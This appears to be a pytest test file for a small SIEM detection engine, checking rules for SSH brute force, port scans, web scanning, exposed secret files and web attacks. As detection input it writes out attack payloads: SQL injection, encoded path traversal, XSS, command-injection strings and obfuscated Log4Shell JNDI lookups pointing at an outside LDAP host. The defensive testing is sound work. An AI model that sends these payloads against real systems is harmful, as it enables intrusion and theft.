from datetime import datetime, timedelta, timezone

from mini_siem import rules
from mini_siem.models import Event

START = datetime(2026, 12, 20, tzinfo=timezone.utc)
IP = "203.0.113.5"


def ssh(second, kind="login_failed", ip=IP, user="root"):
    return Event(START + timedelta(seconds=second), "ssh", kind, ip, {"user": user, "method": "password"})


def web(second, path="/", status=200, agent="Mozilla/5.0"):
    details = {"path": path, "status": status, "agent": agent}
    return Event(START + timedelta(seconds=second), "web", "request", IP, details)


def blocked(second, port):
    return Event(START + timedelta(seconds=second), "firewall", "blocked", IP, {"port": port, "proto": "TCP"})


def names(events):
    return [alert.rule for alert in rules.run_rules(events)]


def test_brute_force_threshold():
    assert names([ssh(i) for i in range(4)]) == []
    assert names([ssh(i) for i in range(5)]) == ["ssh_brute_force"]


def test_slow_failures_are_not_brute_force():
    assert names([ssh(i * 60) for i in range(20)]) == []


def test_failures_from_different_ips_are_not_combined():
    assert names([ssh(i, ip=f"203.0.113.{i}") for i in range(9)]) == []


def test_one_long_attack_is_one_alert():
    [alert] = rules.run_rules([ssh(i) for i in range(500)])
    assert alert.count == 500


def test_separate_attacks_are_separate_alerts():
    assert len(names([ssh(i) for i in range(5)] + [ssh(7200 + i) for i in range(5)])) == 2


def test_login_after_brute_force_is_critical_and_first():
    events = [ssh(i) for i in range(5)] + [ssh(30, "login_ok")]
    assert names(events) == ["ssh_login_after_brute_force", "ssh_brute_force"]


def test_login_before_or_long_after_attack_is_not_critical():
    attack = [ssh(100 + i) for i in range(5)]
    assert names([ssh(0, "login_ok"), *attack]) == ["ssh_brute_force"]
    assert names([*attack, ssh(3600, "login_ok")]) == ["ssh_brute_force"]


def test_port_scan_needs_distinct_ports():
    assert names([blocked(i, 443) for i in range(50)]) == []
    assert names([blocked(i, 1000 + i) for i in range(10)]) == ["port_scan"]


def test_request_flood():
    assert names([web(i * 0.5) for i in range(99)]) == []
    assert names([web(i * 0.5) for i in range(100)]) == ["request_flood"]


def test_path_scan_ignores_one_missing_page():
    assert names([web(i, "/yok", 404) for i in range(30)]) == []
    assert names([web(i, f"/{i}", 404) for i in range(15)]) == ["web_path_scan"]


def test_attack_patterns_see_through_encoding():
    for path in ("/?id=1+UNION+SELECT+1", "/?f=%252e%252e%252fetc", "/?q=%3Cscript%3E"):
        assert names([web(0, path)]) == ["web_attack_pattern"], path
    assert names([web(0, "/student-union/select-courses"), web(1, "/ara?q=javascript")]) == []


def test_scanner_agents_become_one_alert_per_ip():
    agents = [
        "sqlmap/1.9#stable (https://sqlmap.org)",
        "Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)",
        "Fuzz Faster U Fool v2.1.0",
        "SQLMAP/1.9",
    ]
    [alert] = rules.run_rules([web(i, agent=agent) for i, agent in enumerate(agents)])
    assert (alert.rule, alert.severity, alert.count) == ("web_scanner_agent", "low", 4)
    assert alert.evidence["tools"] == ["ffuf", "nmap", "sqlmap"]


def test_ordinary_agents_are_not_scanners():
    agents = ["", "Mozilla/5.0 (X11; Linux x86_64) Firefox/140.0", "curl/8.5", "python-requests/2.32", "Nmapper/1.0"]
    assert names([web(i, agent=agent) for i, agent in enumerate(agents)]) == []


def test_served_sensitive_files_are_reported():
    paths = ["/.env", "/.env.production?x=1", "/%2Egit/config", "/.ssh/id_rsa", "/wp-config.php.bak", "/yedek/db.sql.gz"]
    for path in paths:
        [alert] = rules.run_rules([web(0, path)])
        assert (alert.rule, alert.severity) == ("web_sensitive_file", "high"), path
    assert names([web(0, "/db.sql", 206)]) == ["web_sensitive_file"]


def test_blocked_or_harmless_files_are_not_leaks():
    assert names([web(0, "/.env", 404), web(1, "/.git/config", 403), web(2, "/db.sql", 301)]) == []
    harmless = ["/.env.example", "/environment", "/blog/.github/x", "/sql", "/ara?q=/.env", "/wp-config.php", "/id_rsa.pub"]
    assert names([web(i, path) for i, path in enumerate(harmless)]) == []


def test_dumping_a_git_repo_is_one_alert():
    [alert] = rules.run_rules([web(i, f"/.git/objects/{i}") for i in range(50)])
    assert alert.count == 50 and len(alert.evidence["paths"]) == 10


def test_command_injection_needs_a_separator_and_a_command():
    for path in ("/ping?host=1.1.1.1;cat+/etc/hosts", "/?h=a%7Cwhoami", "/?h=$(id)", "/?h=x%26%26wget+http://k", "/?h=%60id%60"):
        [alert] = rules.run_rules([web(0, path)])
        assert alert.evidence["attack"] == "Komut enjeksiyonu", path
    harmless = ["/urun;id=5", "/ara?q=cat", "/a?x=1&id=2", "/ara?q=kedi;category", "/?q=a|b"]
    assert names([web(i, path) for i, path in enumerate(harmless)]) == []


def test_log4shell_and_its_disguises():
    for path in ("/?x=$%7Bjndi:ldap://203.0.113.9/a%7D", "/$%7B$%7Blower:j%7Dndi:ldap://k%7D", "/$%7B$%7B::-j%7Dndi:rmi://k%7D"):
        [alert] = rules.run_rules([web(0, path)])
        assert alert.evidence["attack"] == "Log4Shell", path
    assert names([web(0, "/fiyat?tutar=$%7Btutar%7D")]) == []


def test_attack_patterns_are_also_searched_in_the_user_agent():
    [alert] = rules.run_rules([web(0, "/", agent="${jndi:ldap://203.0.113.9/a}")])
    assert (alert.rule, alert.evidence["attack"]) == ("web_attack_pattern", "Log4Shell")
    assert names([web(0, "/", agent="Mozilla/5.0 (compatible; curl; wget)")]) == []


def test_thresholds_come_from_the_settings():
    strict = rules.Settings(brute_force_failures=3, brute_force_seconds=10)
    assert [a.rule for a in rules.run_rules([ssh(i) for i in range(3)], strict)] == ["ssh_brute_force"]
    assert rules.run_rules([ssh(i * 20) for i in range(5)], strict) == []


def test_http_brute_force_is_separate_from_ssh():
    def http(second):
        return Event(START + timedelta(seconds=second), "nginx_error", "login_failed", IP, {"user": "admin"})

    assert names([http(i) for i in range(5)]) == ["http_brute_force"]
    assert names([http(i) for i in range(3)] + [ssh(i) for i in range(3)]) == []


def test_many_ips_on_one_account_are_one_alert():
    events = [ssh(i * 30, ip=f"203.0.113.{i}") for i in range(12)] + [ssh(400, ip="203.0.113.7")]
    [alert] = rules.run_rules(events)
    assert (alert.rule, alert.ip, alert.count) == ("ssh_distributed_brute_force", "203.0.113.7", 13)
    assert len(alert.ips) == 12


def test_many_ips_on_different_accounts_or_slowly_are_not_distributed():
    assert names([ssh(i, ip=f"203.0.113.{i}", user=f"user{i}") for i in range(20)]) == []
    assert names([ssh(i * 120, ip=f"203.0.113.{i}") for i in range(20)]) == []


def test_login_after_distributed_attack_is_critical():
    attack = [ssh(i, ip=f"203.0.113.{i}") for i in range(10)]
    critical, distributed = rules.run_rules([*attack, ssh(60, "login_ok", ip="203.0.113.3")])
    assert (critical.rule, critical.severity) == ("ssh_login_after_distributed_brute_force", "critical")
    assert critical.ip == "203.0.113.3" and critical.evidence["failed_attempts"] == 10
    assert distributed.rule == "ssh_distributed_brute_force"


def test_owner_login_during_distributed_attack_is_not_critical():
    attack = [ssh(100 + i, ip=f"203.0.113.{i}") for i in range(10)]
    only_attack = ["ssh_distributed_brute_force"]
    assert names([*attack, ssh(160, "login_ok", ip="192.0.2.1")]) == only_attack  # Saldırıya katılmamış IP.
    assert names([*attack, ssh(102, "login_ok", ip="203.0.113.1")]) == only_attack  # Eşik aşılmadan önce.
    assert names([*attack, ssh(3600, "login_ok", ip="203.0.113.1")]) == only_attack  # Çok sonra.


def test_every_ip_that_gets_in_is_reported():
    attack = [ssh(i, ip=f"203.0.113.{i}") for i in range(10)]
    logins = [ssh(60 + i, "login_ok", ip=f"203.0.113.{i % 2}") for i in range(4)]
    assert names([*attack, *logins]).count("ssh_login_after_distributed_brute_force") == 2
